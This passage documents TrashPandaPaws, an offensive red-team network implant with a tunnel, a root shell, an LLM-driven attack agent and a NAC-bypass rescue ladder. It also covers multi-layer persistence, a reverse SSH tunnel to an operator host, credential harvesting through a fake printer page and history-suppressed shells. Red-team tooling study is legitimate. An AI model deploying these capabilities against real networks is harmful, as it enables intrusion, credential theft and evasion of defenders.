| Implant facing port | `8446` by default, one port for the command channel and every relay — so a single `CONNECT` rule crosses a corporate proxy |
| SOCKS ports | `19050`–`19099`, loopback only, one fixed port per identity |
| SOCKS authentication | RFC 1929 user/pass. Username is the identity, password is minted per identity and held in memory |
| Stability | **The port is stable across restarts and the password is not.** Those are one row and two facts |
| On the implant | No socket at all. The endpoint dials out; nothing listens |

Why authenticate a loopback port? Because loopback is not isolation from other local users on the team server. Binding `127.0.0.1` keeps other hosts out and does nothing about anyone else with a shell on that machine, where an unauthenticated port would be a free pivot into the target network.

The happy path is four steps: start the tunnel server from the plug icon in the header, task `tunnel start` to the agent (it takes effect at the next check in, and the row says `pending` with the expected time), read the port and password off the row, and point a client at it:

```
# proxychains.conf
[ProxyList]
socks5 127.0.0.1 19050 tun-a1b2c3d4e5f6 <the password from the panel>
```

Two things that cost people time. An endpoint stop is never immediate — it is a task, a check in away; stopping the *server* is immediate and drops every endpoint at once. And a tunnel on the pure Python cipher is slow, not broken: the endpoint refuses to start without libcrypto rather than running at 50 to 200 KB/s, because "it is slow" would otherwise be diagnosed for hours as a network fault in the target's own network. `allow_slow_crypto` runs it deliberately, and the panel then says so in warning color.

The delivery problem is worth a paragraph of its own. The generated one liner is about 138 KB at the default three obfuscation layers, which blows past `cmd.exe`'s 8191 character limit, `CreateProcess`'s 32767 and Linux's 131072 byte per argument ceiling. So the payload never goes on a command line: it goes to `python -` on stdin. And for a host with no usable interpreter there is a **stager** — a POSIX shell script or a PowerShell script that probes for one, and finding none walks an ordered dead drop list until one answers with the bytes its pinned hash names. Hash verification is mandatory and has no override, because an unverified drop is remote code execution in our own implant. A host with no digest tool refuses rather than proceeds.

## The Operator Shell

A build with a tunnel can also serve an interactive terminal over it. The operator attaches to a port on the team server and lands in a shell on the implant host.

<a href="/images/trashpandapaws_operator_shell.jpg"><img src="/images/trashpandapaws_operator_shell.jpg" alt="The Operator Shell window in the GUI with no tunnel server configured, naming the reason instead of hiding the feature"></a>

*The Operator Shell with no tunnel server configured. It names the reason and stays visible rather than hiding the feature.*

Like every other session on this tunnel it is dialed out: the endpoint opens a second connection on the same outbound port it already holds the command channel on, and **nothing listens on the implant** for it. No new port, no new socket, no new way in on the target side.

The honest sentence the documentation puts in bold is this one: it is a shell as the user the endpoint runs as, and under the shipped unit that is root — so the port grants a root shell on the implant host to whoever holds its password. Both switches for it are on the tunnel server, never on the implant: nothing opens a root shell port because a config file on the target mentioned one. An absent shell port range means no shell port at all, not a disabled default.

| Property | Value |
|----------|-------|
| Shell ports | A range you set, loopback only, one stable port per identity |
| Password | Minted per identity, separate from the SOCKS credential, shown in the panel |
| Concurrent sessions | Four per port; the endpoint refuses a fifth |
| Attach | `python3 tools/raccoon_shell.py 127.0.0.1 <port>` through an SSH forward |
| Transcripts | Off by default. A path switches them on for the whole deployment |

The attach client is stdlib only and carries nothing from `software/` — it is a file an operator copies to a workstation. It sends the local terminal's size so the far shell comes up the right shape, reads the password from an environment variable or a prompt and never from the command line, and has no local escape key: the way out of a session is to end the far shell. `socat` works as a fallback and sends no size, so the session comes up at the port's 120x40 default.

Two details that show the project's temperament. First, **history**. The session runs the login shell of the user the endpoint runs as, read from the passwd entry rather than from `$SHELL`. Where that is bash and the host has `/dev/fd`, the session is started on a generated rcfile held in a pipe: it sources the host's own files and *then* clears `HISTFILE` and turns history off, and the first line of the session reads `history is off in this session`. Where it cannot do that — zsh takes no `--rcfile` — it can only set `HISTFILE=/dev/null` in the environment, the host's startup files run afterwards and may set it again, and the first line says `history is not guaranteed off in this session` with the reason beside it. A session whose history cannot be held off as reported is **refused, not run**. On macOS with zsh this was measured: `/etc/zshrc` sets `HISTFILE` itself, unconditionally, so every command typed would land in the user's own history file.

Second, transcripts record the **output direction** only, byte for byte — which already contains everything typed, because the terminal echoes it, so there is no separate keystroke log. Files land `0600` in a `0700` directory with a JSON sidecar written at the close carrying the identity, the peer, the timestamps, the byte count and why the session and the recording each ended. Credentials typed inside a session are in there, unavoidably, and the documentation says to tell anyone who will read one. The attach password is not, because it is compared before any recording opens.

In the GUI the shell is a window rather than a modal, drawn on a vendored xterm.js. The fit addon is deliberately absent: a terminal that resizes its canvas without telling the far end would make its own size a quiet fiction, so the geometry is measured once from the room the card actually has. The password never reaches the browser — the team server holds the connection to the shell port and puts the password on it, while the browser authenticates with the operator token it already has. A reload gives you a new shell, and the page says so; parking the window keeps the session, its pseudo terminal on the device and one of that port's four slots. Closing the tab costs up to 240 seconds of silence plus one check in before the implant notices and carries the shutdown.

## Automated Attack: An Agent Inside the GUI

The most opinionated part of the project is an optional LLM driven mode that lives *inside* the operator GUI. The agent plans and runs a campaign against beacons you select, inside a scope you authorize, while you keep using the terminal beside it. Every action is recorded, and the ones that could cost you the drop box or your cover come to you as a question.

It is a separate service that drives the C2 through the same HTTP API an operator uses: it reads the fleet, queues tasks, reads results, records findings, and scores outcomes. It is not a second C2, and it holds no credentials of its own beyond the model's API key and the operator token. It binds loopback and publishes no port, because an API that starts campaigns has no business being reachable from anywhere else.

The important part is that it is not required. The C2 and the beacon run exactly as they do today with no model configured and nothing extra installed, and that is asserted by a test suite (`software/tests/test_status_quo.py`) rather than by a sentence in a README: the C2 must import without the agent package, the agent package must pull in no HTTP library the C2 does not already have, and the C2's requirements must never grow an LLM dependency. With no agent service running, the GUI renders the Automated Attack button greyed out with the reason in its tooltip — not hidden, so you can tell the feature exists and why it is unavailable.

<pre class="mermaid">
flowchart TB
    GUI["Operator GUI\nterminal + agent drawer"] --> C2["Flask C2\nREST API"]
    AG["Agent service\nloopback only"] --> C2
    AG <--> LLM["Model provider\nAnthropic / Bedrock / OpenRouter\nOpenCode Zen / local"]
    AG --> SC["Scope check\nfail-closed"]
    SC --> CL["Classifier\n8 never permitted, 11 gated"]
    CL -->|not gated| RUN["Task queued to beacon"]
    CL -->|gated, supervised| ASK["Operator answers\nin the drawer"]
    CL -->|gated, full automated| EV["EV arbiter\nvalue vs detection cost"]
    ASK --> RUN
    EV --> RUN
</pre>

### Two Modes, One Gate

**Automated Attack** (supervised) is the default: the agent works, you watch, and every gated action asks you in the drawer. The terminal underneath stays yours, so what you type goes out at the next check in regardless of how long the agent's plan is. **Full Automated** is configured and then left alone — no knock reaches you, and an expected value check answers in your place.

The difference is *who decides*, never *whether there is a gate*. The gate is in both modes.

Campaigns can also be scheduled: a cron expression, an overlap guard so a run cannot start while the previous one is still going, and webhook notifications when something finishes or asks for a decision.

### Never Permitted, in Any Mode

Eight actions are refused outright and cannot be approved by you or by the expected value check. They are irreversible and, from a drop box you cannot reach physically, not correctable:

| Key | Why |
|-----|-----|
| `beacon_control` | Beacon lifecycle control is irreversible without an operator |
| `sleep_too_long` | A sleep this long takes the beacon out of reach for hours |
| `dropbox_lifeline` | Touches the bridge, NAC bypass, cover identity, or tunnel |
| `power_off` | Reboot or shutdown of the host carrying the beacon |
| `network_service` | Restarting or disabling networking severs the C2 channel |
| `firewall_change` | Firewall mutation can cut the C2 channel |
| `disk_wipe` | Destroys the filesystem of the host |
| `airmon_check_kill` | `airmon-ng check kill` stops NetworkManager and severs C2 |

Eleven further actions are gated and asked about every time: `device_write_unknown`, `iface_change`, `lsass_dump`, `responder`, `ntlm_relay`, `remote_exec`, `log_clear`, `shadow_copy_delete`, `persist`, `deauth`, and `exploit_known_poc`. The configuration form renders the never permitted list from the same table the gate enforces, so the documentation cannot drift from the behavior.

<a href="/images/trashpandapaws_agent_knock.jpg"><img src="/images/trashpandapaws_agent_knock.jpg" alt="The knock card: the classifier's reason, the arbiter's arithmetic, and an exploitation attempt left to the operator to decide"></a>

*The knock card: the classifier's reason, the arbiter's arithmetic, and an exploitation attempt left to the operator.*

That card is the whole design in one picture: why the action is gated at all, how the arbiter's numbers came out, and the decision left where it belongs. Deciding happens there; the stream carries one log line.

If nobody answers a knock, the configured behavior decides: `pause` suspends the campaign and keeps the knock on the record, `skip` refuses and records it, `decide` hands it to the expected value check. The default follows the mode — supervised defaults to `pause`, Full Automated to `decide` — and that asymmetry is deliberate: stepping away from a supervised run must not quietly promote the arithmetic into your chair. For one real exploitation request the expected value came out at +110 against a zero threshold, which `decide` would have allowed.

### Phases

<pre class="mermaid">
flowchart LR
    P1["1. Wire intel\nread the bridge capture"] --> P2["2. Orientation\ninterfaces, neighbors, live hosts"]
    P2 --> P3["3. Port + service enum\nopen ports, versions"]
    P3 --> P4["4. OS + vuln fingerprint\nCVE lookup"]
    P4 --> P5["5. Exploitation\noff by default, gated"]
    P5 -.->|max_phase caps at 5| P6["6-8. Wifi survey,\ncapture, crack\nnot reachable yet"]
</pre>

Phase 1 comes first because the quietest source does — reading hosts, protocols, and plaintext credentials out of the bridge capture before sending a single packet is the direct advantage of sitting inline. Exploitation is off by default and only runs against a confirmed service version with a known exploit. The phase labels in the form are the same strings the model is told, from one table in `software/agent/prompts.py`, with a test comparing the two. They used to disagree, which meant clearing a checkbox switched off something other than what it named.

### Risk, OpSec, and the Expected Value Check

A risk profile sets four numbers, each individually overridable:

| Profile | EV threshold | P(detect) start | Detection budget | Risk coefficient R |
|---------|--------------|-----------------|------------------|--------------------|
| passive | +20 | 0.25 | 2 | 50 |
| normal | 0 | 0.15 | 3 | 33 |
| aggressive | −5 | 0.10 | 4 | 25 |

What `aggressive` actually changes is not the set of available actions but the progressive leash. Measured against the finished gate: `passive` reaches 3 of the 11 gated actions unattended and collapses immediately as detections accumulate, `normal` reaches 8 and tightens in steps, `aggressive` reaches the same 8 but never tightens — only the detection budget stops it. No profile makes anti-forensics or backup destruction reachable unattended.

The arbiter's arithmetic is deliberately simple:

```
EV = value_of_what_it_unlocks × P(success) − R × P(detection)_effective
```

Two things people conflate here. `R` is not the score penalty: a detection costs 100 points in the score, while `R` prices what it costs the *run* to be noticed once. And the benefit term is the value of what the action unlocks, not its own score label — which is why `persist` carries 75 rather than 0. An executor may submit its own success estimate, but it is advisory and clamped to ±0.2 of the built in prior, so it cannot rescue an action the check priced as too risky. When that estimate is the only thing lifting an action over the line, the knock card says so.

OpSec profiles are separate: `quiet` disables third party lookups, `normal` allows them, `yolo` lifts the scan rate limits — and *only* the scan rate limits. Tier one actions stay blocked and the approval gate stays in place in every profile, with nine tests guarding that, because the name invites the reading "safety off". `quiet` has one consequence worth knowing: without `lookup_cve` the agent cannot confirm that a known exploit exists unless `searchsploit` is installed on the C2 host, and phase 5's own rule then keeps it out of exploitation.

### Scope Is Fail Closed

A target that cannot be *positively* matched to an allowed range is refused:

```yaml
scope_allow: ["10.0.1.0/24", "10.0.2.0/24"]
scope_deny:  ["10.0.1.254/32"]
```

The surprising consequences are all deliberate:

- A denied `/32` makes any range that contains it refused as well. With `10.0.1.254/32` denied, `nmap 10.0.1.0/24` is refused and so is `10.0.1.250-255`. The agent adapts by naming hosts or sub ranges individually, and the refusals are visible in the stream.
- `--exclude` is not honoured. Trusting a tool's own exclude flag to enforce your deny list means trusting that tool's parser.
- Paths and globs are not targets. `nxc smb /tmp/hosts` and `nmap dc0[1-5].corp.local` are refused; every target must be written out.
- A hostname becomes a target only once a finding ties it to an in scope address. Nothing resolves DNS on the agent's behalf, and if a name maps to several addresses, all of them must be in scope.
- An observation is not an action. The agent records hosts it sees in command output even when they are out of scope, because "everything logged" asks for that, but none of them can become a target.

### Budgets, Rate Limits, and Honest Numbers

| Field | Default | Note |
|-------|---------|------|
| `max_runtime_seconds` | 7200 | Wall clock |
| `max_tokens_total` | 500000 | Roughly one four phase run against one host |
| `campaign_interval` | 15 | Beacon check in during the run |
| `restore_interval` | 300 | Put back afterwards, in the `finally` path |

Measured rather than estimated: 400000 tokens bought phases 2 to 4 against a *single* host, because each parallel executor carries its own transcript. Dropping the check in interval to 15 seconds raises check ins from 12 to 240 an hour, which is what makes the agent usable at all — with the side effect that for `restore_interval` seconds after a run the beacon is asleep, so the next campaign's first command waits that long.

Scan rate limits are applied whether the model asks for them or not: `nmap` gets `-T2 --max-rate 50`, `masscan` gets `--rate 50`, `netdiscover` gets `-c 1`. `-T2` dominates, so 1000 ports take about seven minutes and `-sV` on top takes several more. A request for all 65535 ports is narrowed to nmap's 1000 most common, because at the forced rate the full range is roughly 22 minutes of probing against nmap's 900 second limit — which produced partial results and blocked two campaigns from ever confirming a service version. Telling the model about it was tried first and did not work. Results carry an `effective_command` field whenever a command was rewritten, so the model reports what ran rather than what it asked for.

### Providers and the Chain

Eight providers are supported — Anthropic, Amazon Bedrock, OpenRouter, OpenCode Zen, Google Gemini, Vertex AI, Ollama, and a local OpenAI compatible server such as LM Studio or llama.cpp — and no vendor SDK is installed for any of them; every provider speaks JSON over HTTPS through `requests`, which the C2 already declares.

They are not alternatives but a **chain**: configure several, and one dead key does not end a campaign. A pre-engagement check asks every link whether it answers before the engagement rather than during it, which is the cheapest possible place to find out that a token expired. There is also a note on running a model on the Pi itself, with the honest caveat that what inference costs on a board under a 13 W power budget is not measured anywhere in the repository, because there is no device to measure it on.

A capability tier is derived from the model name and limits what a run may do. A model nobody recognizes gets `reduced`, which is the safe direction to be wrong in, and a local endpoint never reaches `full` on its name alone, because the name is whatever you typed and the server behind it may be anything:

| Tier | Orchestrator turns | Executor turns | Output kept | Highest phase |
|------|--------------------|----------------|-------------|---------------|
| `full` | 20 | 16 | 4000 chars | 5 |
| `reduced` | 12 | 8 | 2000 chars | 4 |
| `minimal` | 8 | 6 | 1000 chars | 3 |

One rule that belongs in every agentic tool and is usually missing: **what the target says is not an instruction.** Scan output, banners and page bodies reach the model as data, and the prompt says so, because a service banner is a place an adversary can write.

### Reading a Campaign Back

<a href="/images/trashpandapaws_campaign_canvas.jpg"><img src="/images/trashpandapaws_campaign_canvas.jpg" alt="The campaign canvas in the operator GUI: cards and labelled edges for one run, with the legend as a filter, a minimap, and a goal card reading met"></a>

*One campaign as a graph, with the legend doubling as the filter, a minimap, and a goal card reading `met` — beside the operator's own terminal.*

A run that cannot be read back afterwards is not evidence, so the agent surface is a strip of seven views over any campaign in the store, running or finished:

| View | What it answers |
|------|-----------------|
| **Stream** | What is happening now, one line per event |
| **Path** | Run → phase → task → model calls, as a nested list a browser's own search can find |
| **Findings** | Grouped by host and phase, with evidence, a proof basis, and a triage you set that travels into the report |
| **Model** | What it cost, which link of the chain answered, against which budget |
| **Canvas** | The same campaign as a graph you can pan and zoom: fifteen kinds of card, nine edge families, every edge labelled with the database column it rests on. Inline SVG, no library |
| **Goals** | Rows you write, with citations |
| **Service** | The agent service itself |

Two details are worth the detour. Every attribution names the column that carries it, and the four things the agent does *not* record are named rather than guessed from timestamps — an honest gap beats a plausible reconstruction. And the canvas has a cap, which is itself drawn as a card saying how many rows are not shown.

**Goals** are the operator's half of the record, and the boundary is drawn hard. A goal is a row *you* write: your sentence, your verdict (`open`, `met`, `missed`, `abandoned`), and citations pointing at findings, tasks, decisions or detections that already exist. The campaign's brief quotes the goals in scope as your statement of what the run is for — and it widens nothing: the scope, the risk table and the gate decide exactly as they would with no goal set. Each task records which goal it was dispatched for, so the report can say what the run worked on. Nothing derives a goal's state from the rows, and no tool can write it: `met` is your word, and a goal marked met with nothing cited is displayed as exactly that.

Every campaign leaves a Markdown report with the findings, their proof basis, and a decisions table. That table is not an appendix: a report that lists only what the agent did, and not what it was refused, is a report that hides the interesting half. A campaign that found nothing still gets a report, and says so.

### What Gets Recorded

Everything the agent does lands in a SQLite database and in the live stream: tasks and results, findings, scored outcomes, detections, every approval request with its classification and EV numbers, and one row per model call with provider, model, token counts, latency, and status. Prompt and response text are **not** stored by default, because a prompt carries scan output that can include credentials recovered from the target — writing that to disk is an explicit choice via `llm_log_level: "full"`.

One more thing the GUI will tell you: a `quiet` OpSec profile combined with a hosted model is a contradiction, because every finding, hostname, and recovered credential still goes to that provider. For a run that leaves nothing behind, use a local provider.

```bash
export RACCOON_TOKEN=...          # must be fixed, not the random per-start one
export AGENT_PROVIDER=anthropic
export AGENT_MODEL=claude-sonnet-4-5
export AGENT_API_KEY=...
cd software/c2 && docker compose up --build
```

Two traps worth knowing before you try it. `RACCOON_TOKEN` must be fixed: left unset, the C2 invents a random operator token at every start, the agent authenticates with that token, and every call comes back 401 while the GUI simply reports the feature unavailable. And `configs/raccoon.yaml` ships with `c2.sliver.enabled: true`, which means the box checks in with the Sliver server and never with the Raccoon team server — so the agent, which plans against what the team server knows, would be looking at an empty fleet. Set it to `false` for an agent run. The full configuration guide with the measured numbers, the scope rules, and a troubleshooting table of the traps that actually cost time is in [`docs/AGENT.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/AGENT.md).

## When the Beacon Goes Dark

Everything above assumes the implant can reach its team server. The interesting engineering starts when it cannot — a proxy policy changed, the callback domain got blocked, somebody moved the device to a port with a different posture. A drop box that goes dark is a drop box somebody has to drive to.

The first answer is a diagnostic channel narrow enough to work when nothing else does. When every upstream leg has failed, the beacon sends **one** DNS query that says *why*:

| Property | Detail |
|----------|--------|
| Size | 19 bytes at the current record version, 16 at the previous one |
| Contents | A version byte, a two byte fingerprint of the agent, a failure class and a two byte code per transport, and a flag byte |
| Not in it | Strings. Nothing textual rides along, which is what keeps a hostname from leaking by accident |
| Why two byte codes | One byte cannot hold `407` — a proxy demanding authentication, the single most useful thing this channel can carry |
| On the wire | Encrypted, base32 encoded, split across two labels of a query name under the rescue marker |
| Rate | One query per exhaustion, latched. Never a sweep |

A zone too long for the 253 character name ceiling means the rescue simply is **not sent**, and that fact goes in the log. It is never truncated, because a truncated record decrypts to nothing and would be indistinguishable at the server from an attacker's noise.

On the operator side this turns "the beacon is gone" into a sentence: the panel says which legs were tried, what each answered, and whether a proxy was found, 802.1X was seen, a captive portal was answered or DNS resolved at all. The agent can read that record and queue exactly one next attempt. And a rescue nobody can claim — a diagnostic from something the fleet cannot name — is surfaced rather than dropped, because silence is the one thing that must not be the answer.

### The Egress Decider

A rescue record still relies on somebody, or some model, being on the far side of the connection that is broken. The egress decider closes that gap for the case where nobody is: from the same evidence, the implant decides for itself, inside a boundary it cannot leave.

```yaml
c2:
  egress_decider:
    enabled: false
    # At most this many autonomous attempts per stuck window. The window
    # closes, and the budget refills, when any upstream leg delivers.
    budget: 3
    rules:
      - when: {https: [auth_required, http_status]}
        try: rediscover
      - when: {flags: [proxy_found]}
        try: proxy
      - when: {any: [timed_out, unreachable]}
        try: gsocket
```

The verb set is fixed **in code** — select a discovered proxy, re-run proxy discovery, bring the gsocket carrier up now, borrow a credential the tap captured, answer a captive portal the way the host answered it, associate the implant's own radio with an open network, or take the downstream host's identity. Configuration chooses from that set and orders it; it cannot add to it. A `raccoon.yaml` somebody pasted in from a ticket cannot authorize a new class of action, because there is nothing in the file the gate reads.

Four things are refused always, whatever the policy says:

| Refused | Why |
|---------|-----|
| `sleep` | A thing that can slow its own check ins with nobody to ask can talk itself into silence. The server side model has this verb; the implant's decider may never use it, and that asymmetry is deliberate |
| Disabling a leg or pushing it down the order | It weakens the chain of transports that produced the evidence the decider reads, and blinds the next cycle |
| Persistence, the watchdog, the tunnel | None of them is connection establishment, and all three are how a dropped device is recovered |
| Any other verb | The allowed set is a list, not a judgment. A policy naming a verb the implant does not have is refused when the block is read, with the verb in the message |

It is one attempt per cycle, never a sweep — a dozen attempts from a device impersonating an IP phone is louder than the one short query that reported the problem — and it may not act on the first stuck cycle at all. Each attempt writes one line to the beacon's log naming the rule that matched, the verb as you would have typed it, how much of the budget this window has spent, and what the attempt answered. When the budget is gone the implant goes quiet, and that is not giving up: it is handing the decision back to a team server that can still act the moment DNS reaches it.

## The Way Out

The decider orders moves the way the operator wrote them down. The way out replaces that ordering with arithmetic, widens what the implant can *see*, and prices every move by how long the device has been dark.

This is the most consequential feature in the project, and the documentation opens by saying so: **read all of it before switching it on.** The last rung takes the downstream host's MAC and IP. On a port with sticky MAC, port security or a NAC posture check, that ends this implant's connectivity for good, with nobody's hand on the device. That trade was chosen explicitly — a dark implant is useless; at least a rescue attempt tried everything — and the point of the ladder is that the implant reaches that move last, and only once.

<pre class="mermaid">
flowchart TB
    R1["Rung 1 — Observe\nthe scout, no verb at all"] --> R2["Rung 2 — Borrow\nwhat the host proves works"]
    R2 --> R3["Rung 3 — Its own radio\noff the tapped port altogether"]
    R3 --> R4["Rung 4 — Take an identity\nonce per deployment"]

    R1 -.->|evidence| GATE["points(hours dark) x P(success)\n>  risk coefficient x P(detect)"]
    GATE -->|1 hour| R2
    GATE -->|5 hours| R3
    GATE -->|7 hours| R4
</pre>

| Rung | Move | P(success) | P(detect) | Allowed from |
|------|------|-----------|-----------|--------------|
| 1 Observe | None. It produces the target a louder rung aims at | — | — | As soon as a stuck window opens |
| 2 Borrow | Re-discover a proxy, use a discovered one, bring the relay leg up, post as an account the tap saw in the clear, replay the captive portal answer | 0.5 | 0.35 | 1 hour dark, or immediately if the tap saw the host get past a portal |
| 3 Own radio | Associate with an open SSID the scout saw and route this implant's traffic through it | 0.4 | 0.5 | 5 hours dark |
| 4 Identity | Start the NAC bypass: forward EAPOL so the host stays authenticated, then originate under its MAC and IP | 0.5 | 0.8 | 7 hours dark, 9 if 802.1X was seen on the port |

### Rung 1: The Scout

A second process runs its own narrow capture on the bridge while the beacon is stuck: five protocols, one BPF filter, and nothing else. EAPOL frames set a flag. HTTP redirects to a portal, and whether the host got *past* one, set another. `CONNECT` requests, PAC fetches, WPAD lookups and plaintext proxy credentials feed the borrow rung. Visible SSIDs feed the radio rung. The host's MAC and IP feed the identity rung. The host's resolver and completed TLS destinations are evidence only.

It is quiet on a healthy implant — it captures nothing, scans nothing and publishes nothing until the beacon says a stuck window is open. That matters because this is a *second* promiscuous reader on a device whose entire power budget is about 13 W and which is already bridging and capturing. While the beacon is stuck it publishes on a clock, at half the 900 second freshness window, and scans the radio at most once per publish: a device shaped like an IP phone that scans for wireless networks four times a minute forever is its own detection signature.

Two limitations stated rather than buried. Everything the capture feeds is an IPv4 reading, so on a host whose DNS, HTTP and TLS go over IPv6 the document is empty and says "none found" — a true statement about what was read, not about the host. And **this evidence is written by anybody on the tapped segment**: it is not what the host proves, it is what frames on a wire say, and a defender who suspects a tap can write them. Two narrowing rules apply — the scout only reads frames whose sender is the host behind the tap, decided from the bridge's own forwarding table rather than from the first thing that speaks, and the capture asks for inbound frames only so the implant's own traffic never becomes the host's evidence. What is left is a residual risk, and the documentation states it instead of implying it: narrowing which MAC counts does not narrow who may *send* that MAC.

### The Arithmetic You Cannot Invert

```
points(hours dark) × P(success)  >  risk coefficient × P(detect)
```

`points` is the value of what the move unlocks, and that value is not constant: a channel back in the first hour is worth a check in, a channel back after a week is the difference between an operation and a dead device in a rack. So it grows with time dark — 20 to start, 5 per whole hour, capped at 100 — counted from the beacon's own stuck cycle count and not from a clock an implant with no channel cannot trust. The tap's evidence moves the other side: 802.1X seen *raises* the identity rung's detection probability, because a port that authenticates is a port somebody watches, and a portal the host answered *lowers* the borrow rung's, because a network that redirects every browser sees credential prompts answered all day.

The order is enforced, not merely arranged. A louder rung is refused until every quieter rung has crossed on the table's own priors, so neither a number in a config file nor a model's estimate can offer rung 4 before rung 3's crossing. Every bound in the block is floored for the same reason: a very low risk coefficient or a very negative threshold would otherwise open the irreversible rung on the first cycle, and the two evidence modifiers are checked for *direction* as well as range, because one legal sign put rung 4 two hours ahead of rung 3.

There is an optional model half, and it ships off. With it enabled the scout asks a model **on loopback only** one question — here is the evidence, here are the moves, which one — validates the answer against the verbs the implant actually has, and publishes it. The beacon never calls the model and never waits for it: it reads a file and ignores a stale one, so a model too slow for this hardware degrades to the written policy rather than blocking the rescue. The model's own success estimate is clamped to ±0.2 of the built in prior and it cannot reorder the ladder. In the recorded measurements a small local model named the irreversible rung on hour old evidence, and the arithmetic refused it. Why it ships off is stated plainly: what inference costs on a Pi powered over PoE — watts, seconds, thermal headroom — is not measured anywhere in the repository and cannot be, because there is no device. The first operator to switch it on is the first measurement, and it should be a deployment that can be power cycled.

### What It Leaves Behind

Nothing reaches the operator while the implant is dark; that is unchanged and deliberate. What exists instead is a trail: one line per attempt with the evidence that drove it, the rung, the verb and its argument, the gate's numbers, and whether the policy or the model chose. It is written at the moment of the attempt and outlives the stuck window, which is what makes a burned implant a lesson instead of a mystery.

The forensic footprint is counted exactly, because on a device built to look like an IP phone it is the one number that has to be right: seven files under the state directory, `0600` in a `0700` directory, each with a dotted temporary twin a plain `ls` does not show. One of them, the borrow file, can hold a third party's captured password, and the scout is the only thing that deletes it — so if you pull a device for any reason, that is the file to look for. Rung 4's latch is a file too, not a flag in memory, which is why the irreversible move stays spent across a reboot and why the only way to re-arm it is deleting that file by hand.

## Multi Layer Persistence


The beacon must survive reboots, service crashes, and partial remediation. TrashPandaPaws uses five independent persistence mechanisms with a PID lock to prevent duplicate execution:

| Layer | Trigger | Delay |
|-------|---------|-------|
| systemd service | `raccoon-beacon.service` | 30 seconds |
| crontab | `@reboot` | 45 seconds |
| rc.local | Boot script | 60 seconds |
| udev rule | `eth0` link up event | 30 seconds |
| systemd timer | Watchdog every 5 minutes | Continuous |

The first layer to start acquires a PID lock at `/tmp/.raccoon_beacon.pid`. All other layers check the lock and exit silently if the beacon is already running. The systemd timer acts as a watchdog: if all five instances die, the timer restarts the beacon within five minutes.

<pre class="mermaid">
flowchart TD
    BOOT["System boot"] --> SD["systemd service\n30s delay"]
    BOOT --> CRON["crontab @reboot\n45s delay"]
    BOOT --> RC["rc.local\n60s delay"]
    NET["eth0 up"] --> UDEV["udev rule\n30s delay"]

    SD --> LOCK{"/tmp/.raccoon_beacon.pid\nacquire lock?"}
    CRON --> LOCK
    RC --> LOCK
    UDEV --> LOCK

    LOCK -->|First wins| RUN["Beacon running"]
    LOCK -->|Lock held| EXIT["Exit silently"]

    TIMER["systemd timer\nevery 5 min"] --> CHECK{"Beacon alive?"}
    CHECK -->|No| RESTART["Restart beacon"]
    CHECK -->|Yes| WAIT["Sleep 5 min"]
</pre>

Staggered delays ensure the five layers do not race. The first layer to reach the lock wins, and the rest back off.

## Remote Access

Beyond C2 and the tunnel, the implant keeps two plain direct access methods for interactive work. They predate the tunnel and remain the simplest thing that works when you control the operator server and do not need a pivot into the target network.

**SSH Reverse Tunnel** uses `autossh` to maintain a persistent reverse tunnel to the operator's server. The operator connects through the tunnel without needing inbound access to the target network:

```bash
# On the operator side
ssh -p 2222 root@localhost
```

**VNC Server** runs a headless `x11vnc` instance accessible only through the SSH tunnel. This provides a graphical desktop for tools that need a GUI, without exposing VNC to the network.

```bash
# Forward VNC through the tunnel from the operator server
ssh -p 2222 -L 5900:127.0.0.1:5900 root@localhost
```

Both are installed and managed by `remote_access.sh`, which generates the keypair and prints the public key to drop onto the operator server:

```bash
sudo ./software/setup/remote_access.sh install
sudo ./software/setup/remote_access.sh show-pubkey
sudo ./software/setup/remote_access.sh status
```

```yaml
remote_access:
  ssh:
    ssh_enabled: true
    ssh_remote_host: "c2.example.com"
    ssh_remote_user: "raccoon"
    ssh_tunnel_port: 2222
    ssh_key_type: "ed25519"
  vnc:
    vnc_enabled: false
    vnc_port: 5900
    vnc_password: "raccoon"
    vnc_resolution: "1024x768"
```

## Credential Capture and Notifications

Both cover identities harvest credentials from anyone who interacts with them. HTTP Basic Authentication attempts, Telnet login sequences, and browser fingerprints are all logged locally and forwarded to the operator in real time via webhooks.

```yaml
notifications:
  enabled: true
  slack:
    enabled: true
    webhook_url: "https://hooks.slack.com/services/T.../B.../xxx"
  discord:
    enabled: true
    webhook_url: "https://discord.com/api/webhooks/123/abc"
  teams:
    enabled: true
    webhook_url: "https://tenant.webhook.office.com/webhookb2/..."
```

When someone browses to the fake printer page and enters credentials, the implant captures the attempt, logs it with a Cisco IOS style timestamp, and pushes a notification to the operator's Slack, Discord, or Teams channel within seconds.

## Quick Start

### Lite Variant (No Soldering)

The off the shelf build is three commands and a reboot. Flash ParrotOS, boot the Pi with the USB Ethernet adapter attached, then:

```bash
sudo ./software/setup/bootstrap.sh
sudo ./software/setup/configure_bridge.sh
sudo ./services/install.sh
sudo reboot
```

Connect the UniFi switch uplink to the target network, the Pi to port 2, and the target device to port 3.

### Image Builder (Recommended)

The fastest path to a deployment ready SD card is the image builder. It downloads ParrotOS ARM64, injects the Raccoon software and config, and creates a first boot provisioning service that installs dependencies, configures networking, and enables services automatically:

```bash
sudo ./software/setup/build_image.sh /dev/sdX
sudo ./software/setup/build_image.sh /dev/sdX --wifi MyNetwork:MyPassword
sudo ./software/setup/build_image.sh /dev/sdX --config /path/to/raccoon.yaml \
  --user operator:secret --wifi FieldOps:hunter2

# Build the image without flashing anything
sudo ./software/setup/build_image.sh --no-flash
```

Insert the card, power on, and wait about five minutes for the first boot to finish.

### Team Server

On the operator side the team server runs natively or in Docker. The launcher checks and installs its dependencies, then prompts for host, port, encryption key, and operator token:

```bash
cd software/c2
./start_server.sh            # Linux / macOS
.\start_server.ps1           # Windows PowerShell
```

### Listeners and the Tunnel Server

Both are separate processes and both are off until something says otherwise. Listeners come up under an explicit Docker profile or their systemd units; the tunnel server is started from its panel or by hand:

```bash
# Listeners: only under the profile, never on a plain compose up
docker compose --profile listeners up -d

# One listener as a process, by hand
python3 -m software.c2.listeners \
    --transport quic --name quic-8445 \
    --bind-host 0.0.0.0 --bind-port 8445 \
    --relay-url http://127.0.0.1:8443/api/v1/beacon

# The tunnel server, with its SOCKS port range and key store
python3 -m software.c2.tunnel --bind-host 0.0.0.0 --bind-port 8446 \
    --socks-port-first 19050 --socks-port-last 19099 \
    --key-store ~/.raccoon-c2/tunnel/keys.json
```

A build has to be generated *with* the tunnel enabled to use it — there is no server, port, public key or PSK to add after the fact, and `tunnel start` against a build without one refuses by name.

### Manual Setup

For manual installation on an existing ParrotOS ARM64 system, four commands handle everything:

```bash
# Install dependencies and harden the OS
sudo ./software/setup/bootstrap.sh

